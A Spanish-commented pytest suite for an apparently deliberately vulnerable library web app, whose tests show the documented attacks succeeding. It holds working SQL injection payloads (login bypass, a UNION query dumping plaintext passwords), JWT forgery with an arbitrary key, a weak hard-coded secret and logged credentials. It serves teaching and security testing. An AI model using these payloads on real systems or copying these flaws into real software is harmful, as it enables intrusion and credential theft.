"""Modo VULNERABLE: los ataques documentados SÍ funcionan (evidencia de explotación)."""

import logging

import jwt

from .conftest import BASES, consultar, login


def test_contrasenas_en_texto_plano(vulnerable):
    claves = {fila[0] for fila in consultar(BASES["vulnerable"], "SELECT password FROM usuario")}
    assert claves == {"lector123", "lector456", "admin123"}


def test_vuln01_or_1_igual_1_entra_sin_contrasena(vulnerable):
    respuesta = login(vulnerable, "' OR '1'='1' --", "cualquiera")
    assert respuesta.status_code == 200
    usuario = respuesta.get_json()["usuario"]
    assert usuario["username"] == "lector1"
    # VULN-05 / API3: la respuesta incluye la contraseña.
    assert usuario["password"] == "lector123"


def test_vuln01_comentario_entra_como_bibliotecario(vulnerable):
    respuesta = login(vulnerable, "biblio1'--", "")
    assert respuesta.status_code == 200
    assert respuesta.get_json()["usuario"]["rol"] == "BIBLIOTECARIO"


def test_vuln02_payload_muestra_restringidos_a_un_lector(vulnerable):
    datos = vulnerable.get("/libros", query_string={"q": "%' OR restringido=1 --"}).get_json()
    assert sum(libro["restringido"] for libro in datos) == 3


def test_vuln02_union_vuelca_usuarios_y_contrasenas(vulnerable):
    payload = "%' UNION SELECT id, username, password, rol, nombre_completo, 0, 0 FROM usuario --"
    datos = vulnerable.get("/libros", query_string={"q": payload}).get_json()
    pares = {(fila["isbn"], fila["titulo"]) for fila in datos}
    assert {("lector1", "lector123"), ("lector2", "lector456"), ("biblio1", "admin123")} <= pares


def test_vuln02_errores_sql_se_devuelven_al_cliente(vulnerable):
    respuesta = vulnerable.get("/libros", query_string={"q": "'"})
    assert respuesta.status_code == 500
    # El mensaje de PostgreSQL filtra un trozo de la consulta SQL.
    assert "restringido" in respuesta.get_json()["error"]


def test_vuln09_token_editado_da_rol_de_bibliotecario(vulnerable):
    token_lector = login(vulnerable, "lector1", "lector123").get_json()["token"]
    datos = jwt.decode(token_lector, options={"verify_signature": False})
    datos["rol"] = "BIBLIOTECARIO"
    falsificado = jwt.encode(datos, "cualquier-clave", algorithm="HS256")

    normal = vulnerable.get("/libros", headers={"Authorization": f"Bearer {token_lector}"}).get_json()
    editado = vulnerable.get("/libros", headers={"Authorization": f"Bearer {falsificado}"}).get_json()
    assert len(normal) == 10
    assert len(editado) == 13


def test_vuln05_token_sin_expiracion_y_secreto_debil(vulnerable):
    token = login(vulnerable, "lector1", "lector123").get_json()["token"]
    datos = jwt.decode(token, "bibliosec", algorithms=["HS256"])
    assert "exp" not in datos


def test_vuln07_credenciales_en_el_log(vulnerable, caplog):
    with caplog.at_level(logging.INFO):
        login(vulnerable, "lector1", "lector123")
    assert "pass=lector123" in caplog.text


def test_sin_limite_de_peticiones(vulnerable):
    codigos = {login(vulnerable, "lector1", "mala").status_code for _ in range(30)}
    assert codigos == {401}
